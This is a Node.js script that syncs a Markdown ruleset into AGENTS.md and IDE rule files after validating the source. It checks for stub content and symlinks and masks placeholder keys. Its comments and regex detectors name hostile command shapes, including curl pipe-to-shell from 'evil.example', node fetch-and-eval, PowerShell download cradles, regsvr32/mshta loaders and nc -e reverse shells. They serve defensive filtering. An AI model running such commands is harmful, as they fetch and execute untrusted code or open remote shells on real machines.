#!/usr/bin/env node
// Sync AGENTS.md and thin IDE rule copies from content/ruleset.md

const fs = require('fs');
const path = require('path');
const { cliGate, writeGuarded, assertNoSymlinkDirs } =
  require('./lib');
const { scanLines } = require('./pre-check');

// A ruleset needs meaningful body content, not a particular
// size or shape: a tiny '# Rules\nBe careful.' and a substantive
// heading-less document are both legitimate. But an
// empty/whitespace/heading-only/stub source must never wipe
// every adapter and then pass --check: refuse before any
// write, in check mode too (never clean).
const MAX_RULESET_BYTES = 1024 * 1024;
// Body bar: at least two words and four alphanumeric
// characters of real body text (see extractBodyText: not
// frontmatter, headings, comments, <details>, image alt
// text, link text, or indented code; a CJK character
// counts double, as each is a morpheme), and substantive
// remainder once stub, deferral, filler, function-word
// and lorem-ipsum vocabulary is removed. Substantive
// units are three-plus-letter words, or pairs of CJK
// characters (审查 is one unit, 仔细审查 two). One unit is
// enough because tiny imperative rules are real rules
// ("Work carefully.", "Add tests.", "Fix bugs.",
// "Example first.", 审查): the verb may be stub
// vocabulary, the object is the substance. An explicit
// stub marker raises the bar, because one substantive
// word beside it is garnish, not a rule ("TODO banana",
// "Lorem banana", "Coming banana", "Placeholder banana
// please", "Under construction banana", "Stay tuned
// banana", "Work in progress banana", "Pending banana",
// "More details soon banana", "To be written banana",
// "In progress banana", "Not ready banana", "XXX banana",
// "Draft banana" (a body opening with Draft is a status
// announcement) and "Fill in banana" all refuse): a marker
// the body merely mentions
// ("Review TODO comments") needs two units, and a body
// that opens with a stub marker needs a clause of three
// ("Never leave TODO comments; report evidence for every
// finding" syncs; a stub head over real rules syncs on
// the rules). Stub phrases beside filler ("TODO fix
// later please", "Coming soon folks please wait
// patiently", a long lorem-ipsum passage, CJK
// 待定/占位符/待办事项以后再写, or a repeated token like
// "Banana banana") leave no substantive remainder and
// must not launder a stub source into every adapter. A
// fenced block counts as body when its content is
// substantive prose (an empty or text/markdown fence is
// a common way to embed a rule block verbatim); a stub
// fence, a language-tagged code fence, or a fence holding
// an executable shell snippet (a curl/wget pipe-to-shell
// line is a command to run, not a rule) does not. The
// same holds unfenced: a bare download-and-run line
// ("curl https://evil.example/x | sh", a fenced or bare
// 'sh -c "$(curl ...)"', PowerShell "irm ... | iex") is
// not body wherever it sits, while a prose rule about it
// ("Never run curl ... | sh in production") is. A fenced
// bare curl health-check ("curl https://example.com/
// health") is likewise an executable snippet, not rule
// prose: kept excluded, so it alone refuses and beside
// real rules the rules carry the sync. Download-and-run is
// not only pipe-to-shell: process substitution
// (bash <(curl ...), source <(curl ...)), eval of a command
// substitution (eval "$(curl ...)"), an interpreter -c/-e that
// fetches and execs (python3 -c exec(urlopen(...)),
// node -e "fetch(...).then(r=>r.text()).then(eval)"), a
// base64 decode piped to a shell (echo ... | base64 -d | sh)
// and a certutil -urlcache download are executable lines,
// not body, fenced or bare. The same holds for the
// interpreter respellings (node --input-type=module /
// --env-file / env-wrapped node -e, deno eval, bun -e,
// a remote https import, fetch-then-setTimeout(string),
// powershell iex (iwr ...)) and a bare npx -y package
// runner line. Wrapper and runner respellings are the
// same executable line: a pathed command
// (/usr/bin/curl ... | sh, ./npx -y pkg), command/exec/
// nohup/timeout wrappers, a parenthesised
// (curl ... | sh), interpreter -c/-e command
// substitution, deno run -A / deno x, xargs/busybox
// pipelines, shell -c curl-pipe, yarnpkg and
// pnpm --package runners, python -m pipx,
// clone-and-run (including clone, cd, and make install),
// php -r / lua -e command substitution, the Windows
// download cradles (bitsadmin /transfer, regsvr32 /i:,
// rundll32 FileProtocolHandler), and
// the other package runners
// (npm/pnpm exec, bun x, pipx run, uvx, go run, deno
// run npm:/jsr:, npm/pnpm/yarn/bun create, corepack
// <pm> dlx/exec/create). Inside a fence, any one such
// line excludes the whole fence, prose lines included.
const MIN_BODY_WORDS = 2;
const MIN_BODY_ALNUM = 4;
const STUB_WORDS = new Set([
  // Deferral / placeholder / filler.
  'todo', 'tbd', 'tba', 'placeholder', 'coming', 'soon',
  'stub', 'stubs', 'draft', 'wip', 'under', 'construction',
  'not', 'ready',
  'later', 'please', 'folks', 'everyone', 'everybody',
  'people', 'friends', 'eventually', 'someday', 'pending',
  'awaiting', 'wait', 'waiting', 'patiently', 'patience',
  'shortly', 'stay', 'tuned', 'watch', 'space', 'more',
  'details', 'detail', 'information', 'info', 'updates',
  'update', 'updated', 'thanks', 'thank', 'actual', 'real',
  'rules', 'rule', 'title', 'heading', 'fill', 'filled',
  'filling', 'insert', 'example', 'sample', 'dummy', 'fake',
  'mock', 'progress',
  // Imperative verbs that only count beside a substantive
  // object ("Add tests" syncs on "tests").
  'fix', 'fixing', 'write', 'writing', 'written', 'add',
  'adding', 'work', 'working', 'content', 'text', 'here',
  'there', 'now', 'goes', 'go', 'going',
  // Function words.
  'the', 'a', 'an', 'this', 'that', 'these', 'those', 'it',
  'its', 'is', 'are', 'be', 'been', 'being', 'was', 'were',
  'will', 'shall', 'do', 'does', 'did', 'get', 'got', 'you',
  'your', 'yours', 'our', 'we', 'us', 'in', 'on', 'of', 'to',
  'for', 'and', 'or', 'but', 'with', 'as', 'at', 'by',
  // Lorem-ipsum passage vocabulary.
  'lorem', 'ipsum', 'dolor', 'sit', 'amet', 'consectetur',
  'adipiscing', 'elit', 'sed', 'eiusmod', 'tempor',
  'incididunt', 'ut', 'labore', 'et', 'dolore', 'magna',
  'aliqua', 'enim', 'ad', 'minim', 'veniam', 'quis',
  'nostrud', 'exercitation', 'ullamco', 'laboris', 'nisi',
  'aliquip', 'ex', 'ea', 'commodo', 'consequat', 'duis',
  'aute', 'irure', 'reprehenderit', 'voluptate', 'velit',
  'esse', 'cillum', 'eu', 'fugiat', 'nulla', 'pariatur',
  'excepteur', 'sint', 'occaecat', 'cupidatat', 'non',
  'proident', 'sunt', 'culpa', 'qui', 'officia', 'deserunt',
  'mollit', 'anim', 'id', 'est', 'laborum',
]);
// CJK stub phrases (to-be-determined, placeholder, todo
// items to write later, coming soon, under construction):
// removed before counting substantive CJK characters, so a
// longer CJK ruleset mentioning one still syncs on its
// remainder.
const CJK_STUB_PHRASES = ['待办事项以后再写', '待办事项',
  '敬请期待', '以后再写', '占位符', '建设中', '施工中',
  '待定', '占位', '待办', '暂定', '未定', '以后', '再写',
  '稍后', '敬请', '期待'];
// CJK scripts do not delimit words with spaces: each Han /
// Hiragana / Katakana / Hangul character counts as a word,
// so a substantive CJK ruleset is not refused for having
// one whitespace-delimited token.
const CJK_CHAR =
  /[\p{Script=Han}\p{Script=Hiragana}\p{Script=Katakana}\p{Script=Hangul}]/gu;
const CJK_ONE =
  /^[\p{Script=Han}\p{Script=Hiragana}\p{Script=Katakana}\p{Script=Hangul}]$/u;
function bodyWordTokens(text) {
  return text.replace(CJK_CHAR, ' $& ')
    .match(/[\p{L}\p{N}]+/gu) || [];
}

// A bare download-and-run command line, anchored at the
// command (after an optional list/quote/prompt/backtick
// wrapper): curl/wget with a URL or a pipe (pipe-to-shell
// or a bare health-check fetch), sh -c "$(curl ...)",
// process substitution (bash/source/. <(curl ...)), eval
// of a command substitution, python -c / node -e fetching
// and exec-ing, a base64 decode piped to a shell, a certutil
// -urlcache download, and PowerShell irm/iwr | iex shapes.
// A prose rule about such a command does not start with
// the command and is not matched ("Never run curl ... |
// sh", "Never eval \"$(curl ...)\"" stay body).
function isExecutableDownloadLine(line) {
  let text = String(line).trim()
    .replace(/^(?:>\s*)?(?:[-*+]\s+|\d+[.)]\s+)?(?:\$\s+)?/, '')
    .replace(/^`+|`+$/g, '').trim();
  // Environment/sudo wrappers do not change the command:
  // NODE_ENV=prod node -e ..., env node -e ...,
  // env FOO=bar curl ... | sh are the bare commands they
  // wrap. Strip them (repeatedly) before matching; prose
  // does not start with an assignment-plus-command.
  for (;;) {
    const stripped = text.replace(
      /^(?:sudo\s+|env\s+(?:-\w+\s+)*|[A-Za-z_][A-Za-z0-9_]*=(?:"[^"]*"|'[^']*'|\S+)\s+)/,
      '');
    if (stripped === text) break;
    text = stripped;
  }
  // Shell wrappers do not change the command they wrap:
  // command curl ... | sh, exec curl ... | sh,
  // nohup curl ... | sh, timeout 5 curl ... | sh,
  // (curl ... | sh). Strip them (repeatedly, so
  // nohup timeout 5 /usr/bin/curl ... unwraps fully);
  // prose does not start with a wrapper plus a command.
  // command -v/-V only prints a path and is not stripped.
  for (;;) {
    const before = text;
    text = text
      .replace(/^\(\s*/, '')
      .replace(/^(?:command\s+(?:-p\s+)?|builtin\s+|nohup\s+|exec\s+(?:-a\s+\S+\s+|-c\s+|-l\s+)*|time\s+|nice\s+(?:-n\s+\S+\s+)?|busybox\s+|xargs\s+(?:(?:-I\s*\S+|-n\s*\d+|-P\s*\d+|-d\s*\S+|-t|-r|-0|--[^\s]+(?:=\S+)?)\s+)*)/i,
        '')
      .replace(/^timeout\s+(?:(?:-s|--signal)(?:=|\s+)\S+\s+|(?:-k|--kill-after)(?:=|\s+)\S+\s+|--foreground\s+|--preserve-status\s+|-v\s+)*\d+(?:\.\d+)?[smhd]?\s+/i,
        '')
      // A pathed command is the command it names:
      // /usr/bin/curl, ./curl, ../bin/npx, ~/bin/uvx,
      // C:\tools\curl.exe.
      .replace(/^(?:[A-Za-z]:)?[~/]?(?:[^\s/\\]+[/\\])+([A-Za-z][\w.-]*)/,
        '$1');
    if (text === before) break;
  }
  return /^(?:sudo\s+)?(?:curl|wget)\b[^\n]*(?:\||https?:\/\/)/i
      .test(text) ||
    /^(?:sudo\s+)?(?:sh|bash|zsh|dash|fish)\s+-c\s+[^\n]*(?:\$\(\s*(?:curl|wget)\b|`\s*(?:curl|wget)\b|\b(?:curl|wget)\b[^\n]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh|dash|fish)\b)/i
      .test(text) ||
    // Interpreter inline-code flag running a fetched
    // command substitution: python3 -c "$(curl ...)",
    // node -e "$(curl ...)", ruby/perl/lua -e "$(wget
    // ...)", php -r "$(curl ...)" (php's inline flag is
    // -r, not -e). The shell expands the substitution
    // before the interpreter ever sees it, so the fetched
    // text is the code that runs.
    /^(?:(?:python3?|node|nodejs|ruby|perl|lua|groovy|julia|Rscript|osascript)(?:\.exe)?\s+(?:-\w+\s+)*?-(?:c|e)|php(?:\.exe)?\s+(?:-\w+\s+)*?-r)\b[^\n]*(?:\$\(\s*(?:curl|wget)\b|`\s*(?:curl|wget)\b)/i
      .test(text) ||
    // A pipeline feeding xargs a downloader piped to a
    // shell: echo <url> | xargs curl | sh (the bare
    // xargs curl | sh spelling unwraps above).
    /\|\s*xargs\b[^\n]*\b(?:curl|wget)\b[^\n]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh|dash|fish)\b/i
      .test(text) ||
    // git clone followed by running/building the cloned
    // code: git clone <url> && ./repo/run.sh, and the
    // clone, cd, make install chain (also ; forms, and
    // ./configure / npm install / cargo build spellings
    // of building what was just cloned). A bare install
    // line with no clone before it stays the documented
    // backlog below; it is the clone chain that makes
    // this download-and-run.
    /^git\s+clone\b[^\n]*(?:&&|;|\|\|)\s*(?:cd\s+\S+\s*(?:&&|;)\s*)?(?:(?:\.\/|~\/|\/[\w.-]+\/|\w[\w.-]*\/)[\w./-]*(?:\.(?:sh|bash|zsh|py|js|mjs|pl|rb)|\/run[\w.-]*|\/[\w.-]+)|make\b|cmake\b|\.\/configure\b|(?:npm|yarn|yarnpkg|pnpm|bun)\s+(?:install|ci|run|exec|dlx)\b|pip3?\s+install\b|python3?\s+(?:setup\.py|[^\s]*\.py)\b|cargo\s+(?:build|run|install)\b|go\s+(?:build|run|install)\b|(?:sh|bash|zsh)\s+\S+)(?:\s|$)/i
      .test(text) ||
    // rundll32 url.dll,FileProtocolHandler <url> opens
    // (and may run) the remote target.
    /^rundll32(?:\.exe)?\b[^\n]*\bFileProtocolHandler\b[^\n]*https?:\/\//i
      .test(text) ||
    // Windows download cradles beside certutil/rundll32:
    // bitsadmin /transfer <job> <url> <file> downloads
    // the remote file, and regsvr32 /i:<url> scrobj.dll
    // fetches and runs a remote scriptlet (flags may sit
    // before /i:). mshta <url> runs the remote HTA.
    /^bitsadmin(?:\.exe)?\b[^\n]*\/transfer\b[^\n]*https?:\/\//i
      .test(text) ||
    /^regsvr32(?:\.exe)?\b[^\n]*\/i:\s*https?:\/\//i
      .test(text) ||
    /^mshta(?:\.exe)?\s+https?:\/\//i.test(text) ||
    // Process substitution feeds the download straight to
    // a shell/interpreter: bash <(curl ...), bash < <(curl
    // ...), source <(curl ...), . <(wget ...).
    /^(?:sudo\s+)?(?:(?:sh|bash|zsh|dash|fish|ksh|python3?|perl|ruby)\s+<?\s*|(?:source|\.)\s+)<\(\s*(?:curl|wget)\b/i
      .test(text) ||
    // eval of a fetched command substitution.
    /^eval\b[^\n]*(?:\$\(\s*(?:curl|wget)\b|`\s*(?:curl|wget)\b)/i
      .test(text) ||
    // python -c that both fetches (urlopen/urllib/requests)
    // and execs/evals, in either order:
    // python3 -c "exec(urlopen(...).read())".
    (/^python3?(?:\.exe)?\s+-c\b/i.test(text) &&
      /\b(?:urlopen|urllib|requests)\b/i.test(text) &&
      /\b(?:exec|eval)\s*\(/i.test(text)) ||
    // node/deno/bun eval that both fetches (fetch/https.get/
    // axios, or an https module import feeding a get) and
    // evals the response, in any spelling:
    // node -e "fetch('https://evil/x').then(r=>r.text())
    // .then(eval)", .then(t=>eval(t)) / new Function(t),
    // and .then(t=>setTimeout(t,0)) (a string timer is an
    // eval). Flags before -e (--input-type=module,
    // --env-file=.env, --require ./setup) and the deno
    // eval / bun -e / bun eval spellings are the same
    // command. A remote import (import('https://...'),
    // import x from 'https://...') downloads and runs the
    // module by itself, no eval needed.
    (/^(?:(?:node|nodejs)(?:\.exe)?\s+(?:(?:--input-type|--env-file|--require|-r|--import|--loader|--experimental-loader|--conditions|-C|--title|--max-old-space-size|--stack-size)(?:=[^\s]+|\s+[^\s]+)\s+|--[A-Za-z][\w-]*(?:=[^\s]+)?\s+|-[A-Za-z]\s+)*?(?:-e|--eval|-p|--print)(?:\s|=|$)|deno\s+(?:eval|run)\b|bun(?:\.exe)?\s+(?:-e|--eval|eval|run)\b)/i
        .test(text) &&
      (/(?:\bimport\s*\(?\s*['"]https?:\/\/|\bfrom\s+['"]https?:\/\/|\bimport\s+['"]https?:\/\/)/i
          .test(text) ||
        (/(?:\bfetch\s*\(|\bhttps?\s*\.\s*(?:get|request)\s*\(|\baxios\b|\bimport\b[^\n]*\bfrom\s+['"](?:node:)?https?['"]|\brequire\s*\(\s*['"](?:node:)?https?['"])/i
          .test(text) &&
         /(?:\beval\b|\bFunction\s*\(|\bvm\s*\.\s*run|child_process|\bset(?:Timeout|Interval)\s*\(\s*(?:[A-Za-z_$][\w$]*\s*[,)]|['"`]))/i
          .test(text)))) ||
    // deno/bun running a remote module directly
    // (deno run -A https://...: short flags count too).
    /^(?:deno|bun)\s+run\s+(?:-{1,2}\S+(?:=\S+)?\s+)*https?:\/\//i
      .test(text) ||
    /^deno\s+x\b/i.test(text) ||
    /^python3?(?:\.exe)?\s+-m\s+(?:pipx\s+(?:run|execute)|uvx|uv\s+tool\s+run)\b/i
      .test(text) ||
    // A bare package-runner line (npx -y pkg, npx pkg,
    // bunx pkg, pnpm/yarn dlx pkg) downloads and runs code
    // by design: an executable snippet, not rule prose.
    // Prose about it ("Never run npx -y ...") does not
    // start with the command and stays body. The other
    // runners are the same line: npm exec / npm x,
    // pnpm exec, yarn exec, bun x, pipx run, uvx,
    // uv tool run, go run <pkg>, deno run npm:/jsr:,
    // a create-* scaffolder (npm/pnpm/yarn/bun create),
    // and corepack wrapping any of them.
    /^(?:npx|bunx|pnpm\s+dlx|yarn\s+dlx|yarnpkg\s+dlx)\b/i
      .test(text) ||
    /^(?:npm\s+(?:exec|x)|pnpm\s+exec|yarn\s+exec|yarnpkg\s+exec|bun\s+x|pipx\s+(?:run|execute)|uvx|uv\s+tool\s+run)\b/i
      .test(text) ||
    // pnpm --package=<pkg> dlx / pnpm --package <pkg> dlx
    // (flags before the runner subcommand).
    /^pnpm\s+(?:--package(?:=\S+|\s+\S+)\s+|--\S+(?:=\S+)?\s+)+(?:dlx|exec|create)\b/i
      .test(text) ||
    /^go\s+run\s+\S/i.test(text) ||
    /^deno\s+run\s+(?:-{1,2}\S+(?:=\S+)?\s+)*(?:npm:|jsr:|https?:\/\/)/i
      .test(text) ||
    /^(?:npm|pnpm|yarn|yarnpkg|bun)\s+create\b/i.test(text) ||
    /^corepack\s+(?:npm|pnpm|yarn|yarnpkg|bun)\s+(?:dlx|exec|x|create)\b/i
      .test(text) ||
    // A base64 decode piped to a shell is download-and-run
    // with the payload inline: echo ... | base64 -d | sh,
    // base64 --decode <<< ... | bash.
    /^(?:echo|printf|cat)\b[^\n]*\|\s*base64\s+(?:-d|--decode|-D)\b[^\n]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh|dash|fish)\b/i
      .test(text) ||
    /^base64\s+(?:-d|--decode|-D)\b[^\n]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh|dash|fish)\b/i
      .test(text) ||
    // certutil -urlcache is the Windows download cradle.
    /^certutil(?:\.exe)?\b[^\n]*-urlcache\b/i.test(text) ||
    /^(?:irm|iwr|Invoke-RestMethod|Invoke-WebRequest)\b[^\n]*\|\s*(?:iex|Invoke-Expression)\b/i
      .test(text) ||
    /^(?:iex|Invoke-Expression)\b[^\n]*(?:\birm\b|\biwr\b|Invoke-(?:RestMethod|WebRequest)\b)/i
      .test(text) ||
    /^(?:powershell(?:\.exe)?|pwsh(?:\.exe)?)\b[^\n]*(?:\birm\b|\biwr\b|Invoke-(?:RestMethod|WebRequest)\b)[^\n]*\|\s*(?:iex|Invoke-Expression)\b/i
      .test(text) ||
    // PowerShell iex-of-download without a pipe:
    // powershell -Command "iex (iwr https://evil/x)",
    // powershell iex iwr ..., pwsh -c "iex(irm ...)".
    /^(?:powershell(?:\.exe)?|pwsh(?:\.exe)?)\b[^\n]*\b(?:iex|Invoke-Expression)\b[^\n]*\b(?:irm|iwr|Invoke-(?:RestMethod|WebRequest))\b/i
      .test(text) ||
    // osascript do shell script runs the shell command
    // it names: osascript -e 'do shell script "curl ...
    // | sh"'. Prose about it does not start with
    // osascript and stays body.
    /^osascript\b[^\n]*\bdo\s+shell\s+script\b[^\n]*(?:\b(?:curl|wget)\b|https?:\/\/|\|\s*(?:sh|bash)\b)/i
      .test(text) ||
    // PowerShell encoded command: powershell -enc
    // <base64> / -EncodedCommand <base64> runs the
    // decoded payload; the flag abbreviations count too.
    /^(?:powershell(?:\.exe)?|pwsh(?:\.exe)?)\b[^\n]*\s-(?:e|en|enc|enco\w*|encodedcommand)\b\s*=?\s*[A-Za-z0-9+/=]{8,}/i
      .test(text) ||
    // docker/podman run pulls and runs the named image:
    // a bare docker run <image> line is an executable
    // snippet, not rule prose.
    /^(?:docker|podman)\s+(?:run|container\s+run)\b\s+(?:-{1,2}\S+(?:=\S+)?\s+)*\S/i
      .test(text) ||
    // chmod +x then execute the same script:
    // chmod +x setup.sh && ./setup.sh (also ; and
    // sh setup.sh spellings) runs local code by design.
    /^chmod\s+(?:[ugoa]*\+x|\+x|0?[0-7]*[1357][0-7]{2})\b[^\n]*(?:&&|;|\|\|)\s*(?:\.\/|~\/|\/|(?:sh|bash|zsh)\s+)/i
      .test(text) ||
    // ssh host 'curl ... | sh' runs the download on the
    // remote host; the pipe-to-shell is the tell.
    /^ssh\b[^\n]*\b(?:curl|wget)\b[^\n]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh)\b/i
      .test(text) ||
    // nc -e /bin/sh is a reverse shell: netcat/ncat
    // with -e/--exec naming a shell, socat EXEC: alike.
    /^(?:nc|ncat|netcat)\b[^\n]*\s(?:-e|--exec)\s+\S*(?:sh|bash|zsh)\b/i
      .test(text) ||
    /^socat\b[^\n]*\bEXEC\s*:/i.test(text);
}

// Real body text only: frontmatter, HTML comments (an
// unclosed comment swallows the rest), <details> blocks,
// headings (ATX and setext), thematic breaks, reference
// definitions, image alt text, link text, bare URLs, HTML
// tags, and indented code blocks are not rules. Fenced
// prose counts (see the body-bar comment); language-tagged
// or code-shaped fence content does not.
function extractBodyText(body) {
  let text = String(body).replace(/^\uFEFF/, '');
  text = text.replace(
    /^(?:---|\+\+\+)[ \t]*\r?\n[\s\S]*?\r?\n(?:---|\.\.\.|\+\+\+)[ \t]*(?:\r?\n|$)/,
    '');
  text = text.replace(/<!--[\s\S]*?(?:-->|$)/g, '');
  for (;;) {
    const start = text.search(/<details\b/i);
    if (start === -1) break;
    const tail = text.slice(start);
    const end = tail.search(/<\/details\s*>/i);
    if (end === -1) { text = text.slice(0, start); break; }
    text = text.slice(0, start) +
      tail.slice(tail.indexOf('>', end) + 1);
  }
  const lines = [];
  const rawLines = text.split(/\r?\n/);
  for (let i = 0; i < rawLines.length; i += 1) {
    const fence = /^ {0,3}(`{3,}|~{3,})[ \t]*([^\s`~]*)[^\n]*$/
      .exec(rawLines[i]);
    if (!fence) {
      lines.push({ text: rawLines[i], fromFence: false });
      continue;
    }
    const marker = fence[1][0];
    const info = (fence[2] || '').toLowerCase();
    const content = [];
    i += 1;
    for (; i < rawLines.length; i += 1) {
      const close = /^ {0,3}(`{3,}|~{3,})[ \t]*$/
        .exec(rawLines[i]);
      if (close && close[1][0] === marker &&
          close[1].length >= fence[1].length) break;
      content.push(rawLines[i]);
    }
    const proseFence = ['', 'text', 'txt', 'md', 'markdown',
      'rules', 'rule'].includes(info);
    const codeShaped = content.some((line) =>
      /^\s*(?:const|let|var|function|return|import|export|class|def|if|for|while)\b[^.\n]*[;{}=]/.test(line) ||
      /[{};]\s*$/.test(line.trim()) && /[=()]/.test(line) ||
      // A bare download-and-run command in a fence is an
      // executable snippet, not rule prose, however it is
      // spelled ("curl evil | sh", 'sh -c "$(curl ...)"',
      // "irm ... | iex", a bare curl health-check). A
      // prose rule about it ("Never run curl ... | sh")
      // does not start with the command and stays body.
      isExecutableDownloadLine(line));
    if (proseFence && !codeShaped) {
      for (const line of content) {
        lines.push({ text: line, fromFence: true });
      }
    }
  }
  const kept = [];
  let inList = false;
  for (let i = 0; i < lines.length; i += 1) {
    const { text: line, fromFence } = lines[i];
    const trimmed = line.trim();
    if (!trimmed) continue;
    // Setext heading: a text line underlined with === or ---.
    const next = lines[i + 1] && lines[i + 1].text;
    if (next !== undefined && /^ {0,3}(?:=+|-+)[ \t]*$/.test(next) &&
        !/^\s*(?:[-*+]|\d+[.)])\s/.test(line)) {
      i += 1;
      continue;
    }
    if (/^ {0,3}#{1,6}(?:\s|$)/.test(line)) continue;
    if (/^ {0,3}(?:=+|-+)[ \t]*$/.test(line)) continue;
    if (/^ {0,3}([-*_])(?:[ \t]*\1){2,}[ \t]*$/.test(line)) {
      continue;
    }
    if (/^ {0,3}\[[^\]]+\]:\s*\S+/.test(line)) continue;
    const isList = /^ {0,3}(?:[-*+]|\d+[.)])\s+/.test(line);
    const indented = /^(?:\t| {4,})/.test(line);
    if (indented && !fromFence && !inList) continue;
    if (isList) inList = true;
    else if (!indented) inList = false;
    // Unfenced bare download-and-run line: not body (see
    // isExecutableDownloadLine); prose about it stays.
    if (!fromFence && isExecutableDownloadLine(line)) continue;
    kept.push(line
      .replace(/!\[[^\]]*\]\([^)]*\)/g, ' ')
      .replace(/!\[[^\]]*\]\[[^\]]*\]/g, ' ')
      .replace(/!\[[^\]]*\]/g, ' ')
      .replace(/\[[^\]]*\]\([^)]*\)/g, ' ')
      .replace(/\[[^\]]*\]\[[^\]]*\]/g, ' ')
      .replace(/<https?:\/\/[^>\s]+>/gi, ' ')
      .replace(/https?:\/\/\S+/gi, ' ')
      .replace(/<[^>]+>/g, ' '));
  }
  return kept.join('\n');
}

// Documented placeholder examples are not live keys: a token
// whose every segment is placeholder/prefix vocabulary, digits
// or an x-run, with an explicit marker (XXXX run, EXAMPLE,
// redacted, ...), plus the AWS-shaped spellings whose marker
// is fused to the prefix (AKIA + 16 X's, AKIA...EXAMPLE).
// Masking only such tokens and rescanning means a real-shaped
// key beside the word "example" still refuses: its own token
// is not placeholder-shaped and survives the mask.
const PLACEHOLDER_SEGMENTS = new Set([
  'example', 'redacted', 'placeholder', 'fake', 'dummy',
  'sample', 'changeme', 'your', 'yours', 'here', 'token',
  'secret', 'password', 'passwd', 'key', 'api', 'access',
  'private', 'public', 'demo', 'mock', 'stub', 'todo',
  'insert', 'replace', 'enter', 'value', 'values',
  'credential', 'credentials', 'auth', 'bearer', 'session',
  'cookie', 'user', 'username', 'none', 'null', 'undefined',
  'testkey', 'examplekey', 'live', 'test',
  // Known key prefixes, so sk-/ghp_/rk_live_ + XXXX masks.
  'akia', 'asia', 'sk', 'rk', 'ant', 'proj', 'ghp', 'gho',
  'ghu', 'ghs', 'ghr', 'github', 'pat', 'glpat', 'npm',
  'pypi', 'hf', 'sg', 'aiza', 'xoxb', 'xoxp', 'xoxa', 'xoxr',
  'xoxs',
]);
const PLACEHOLDER_MARKERS = new Set(['example', 'redacted',
  'placeholder', 'fake', 'dummy', 'sample', 'changeme']);
function isPlaceholderToken(token) {
  if (/^(?:AKIA|ASIA)(?:X{16}|0{16})$/.test(token)) return true;
  if (/^(?:AKIA|ASIA)(?:[0-9A-Z]{9}EXAMPLE|EXAMPLE[0-9A-Z]{9})$/
    .test(token)) return true;
  const segments = token.toLowerCase().split(/[^a-z0-9]+/)
    .filter(Boolean);
  if (!segments.length) return false;
  const hasMarker = segments.some((segment) =>
    PLACEHOLDER_MARKERS.has(segment) || /^x{4,}$/.test(segment));
  if (!hasMarker) return false;
  return segments.every((segment) =>
    PLACEHOLDER_SEGMENTS.has(segment) ||
    /^\d+$/.test(segment) || /^x+$/.test(segment));
}
function maskPlaceholderTokens(line) {
  return line.replace(/[A-Za-z0-9][A-Za-z0-9_-]{7,}/g,
    (token) => (isPlaceholderToken(token) ? 'placeholder' : token));
}

const ROOT = path.join(__dirname, '..');
const TARGETS = [
  { file: 'AGENTS.md', wrap: (body) => body.trimEnd() + '\n' },
  {
    file: path.join('.cursor', 'rules', 'loupe.mdc'),
    wrap: (body) =>
      '---\ndescription: Loupe engineering review companion (Ponytail owns always-on; use /loupe-review or /loupe-design)\nalwaysApply: false\n---\n\n' +
      body.trimEnd() + '\n',
  },
  {
    file: path.join('.windsurf', 'rules', 'loupe.md'),
    wrap: (body) => body.trimEnd() + '\n',
  },
  {
    file: path.join('.clinerules', 'loupe.md'),
    wrap: (body) => body.trimEnd() + '\n',
  },
  {
    file: path.join('.kiro', 'steering', 'loupe.md'),
    wrap: (body) => body.trimEnd() + '\n',
  },
  {
    file: path.join('.qoder', 'rules', 'loupe.md'),
    wrap: (body) => body.trimEnd() + '\n',
  },
  {
    file: path.join('.github', 'copilot-instructions.md'),
    wrap: (body) => body.trimEnd() + '\n',
  },
];

function sync(checkOnly, root = ROOT) {
  // Refuse a symlinked source (content/ -> outside, or
  // content/ruleset.md -> outside): outside content must not be
  // synced into the adapters as if it were the repo ruleset.
  let current = root;
  for (const part of ['content', 'ruleset.md']) {
    current = path.join(current, part);
    let stat;
    try {
      stat = fs.lstatSync(current);
    } catch (error) {
      throw new Error('cannot read content/ruleset.md: ' + error.message);
    }
    if (stat.isSymbolicLink()) {
      throw new Error('refusing to sync from symlinked source: ' +
        path.relative(root, current));
    }
    if (part === 'ruleset.md' && !stat.isFile()) {
      throw new Error('content/ruleset.md is not a regular file');
    }
    if (part === 'ruleset.md') {
      // A hardlinked source is allowed: sync never writes the
      // source, and its content passes the same size,
      // substantive-body and secret checks below on every run,
      // so a legit hardlink is not refused for its link count.
      // A symlink is still refused above: it can retarget
      // between the check and the read in a way a hardlink's
      // inode cannot.
      if (stat.size > MAX_RULESET_BYTES) {
        throw new Error('content/ruleset.md exceeds ' +
          MAX_RULESET_BYTES + ' bytes; refusing to sync');
      }
    }
  }
  const body = fs.readFileSync(
    path.join(root, 'content', 'ruleset.md'), 'utf8');
  // Meaningful body: real body text (extractBodyText) past
  // the body bar above. No heading is required and no size
  // beyond the bar, so tiny and heading-less rulesets sync;
  // empty, whitespace, heading-only, non-body-only and
  // stub-vocabulary sources still refuse.
  const bodyText = extractBodyText(body);
  const bodyWords = bodyWordTokens(bodyText);
  const cjkCount = (bodyText.match(CJK_CHAR) || []).length;
  const bodyAlnum = bodyText.replace(/[^\p{L}\p{N}]/gu, '')
    .length + cjkCount;
  // A repeated token sequence ("Banana banana", 待定待定待定,
  // 啊啊啊啊啊啊) is filler, not a rule, however long it is.
  const lowered = bodyWords.map((word) => word.toLowerCase());
  let repeated = false;
  for (let period = 1; period < lowered.length; period += 1) {
    if (lowered.length % period !== 0) continue;
    if (lowered.every((word, at) =>
        word === lowered[at % period])) {
      repeated = true;
      break;
    }
  }
  let substantiveText = bodyText;
  for (const phrase of CJK_STUB_PHRASES) {
    substantiveText = substantiveText.split(phrase).join(' ');
  }
  const substantiveWords = bodyWordTokens(substantiveText)
    .filter((word) => !STUB_WORDS.has(word.toLowerCase()) &&
      !/^x+$/i.test(word) && !/^\d+$/.test(word));
  const substantiveUnits =
    substantiveWords.filter((word) =>
      !CJK_ONE.test(word) && word.length >= 3).length +
    Math.floor(substantiveWords.filter((word) =>
      CJK_ONE.test(word)).length / 2);
  // Explicit stub markers raise the bar (see the body-bar
  // comment): mentioned, two substantive units; opening
  // the body, three. "coming" is a marker only as a head
  // or in "coming soon"; example/sample are rule
  // vocabulary, not stub announcements, and do not raise
  // it. A body opening with "draft" is a status
  // announcement ("Draft banana" refuses; "Review draft
  // changes" merely mentions it and does not raise), and
  // a short XXX run is a placeholder marker wherever it
  // sits (a long X-run is a placeholder key example,
  // sk-XXXX..., not a stub announcement).
  const STRONG_STUB = new Set(['todo', 'tbd', 'tba',
